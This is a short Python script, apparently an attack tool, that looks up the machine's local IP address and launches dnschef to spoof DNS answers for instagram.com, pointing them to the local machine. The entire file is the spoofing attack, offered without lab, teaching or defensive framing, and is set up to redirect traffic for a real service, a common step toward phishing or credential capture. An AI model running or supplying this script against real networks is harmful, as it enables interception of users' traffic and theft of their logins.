import socket
import subprocess

def get_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    finally:
        s.close()

local_ip = get_ip()
domain = "instagram.com"
print(f"[+] Spoofing {domain} to {local_ip}")
print("[*] Starting dnschef...")

subprocess.call([
    "dnschef",
    "--fakeip", local_ip,
    "--domain", domain
])
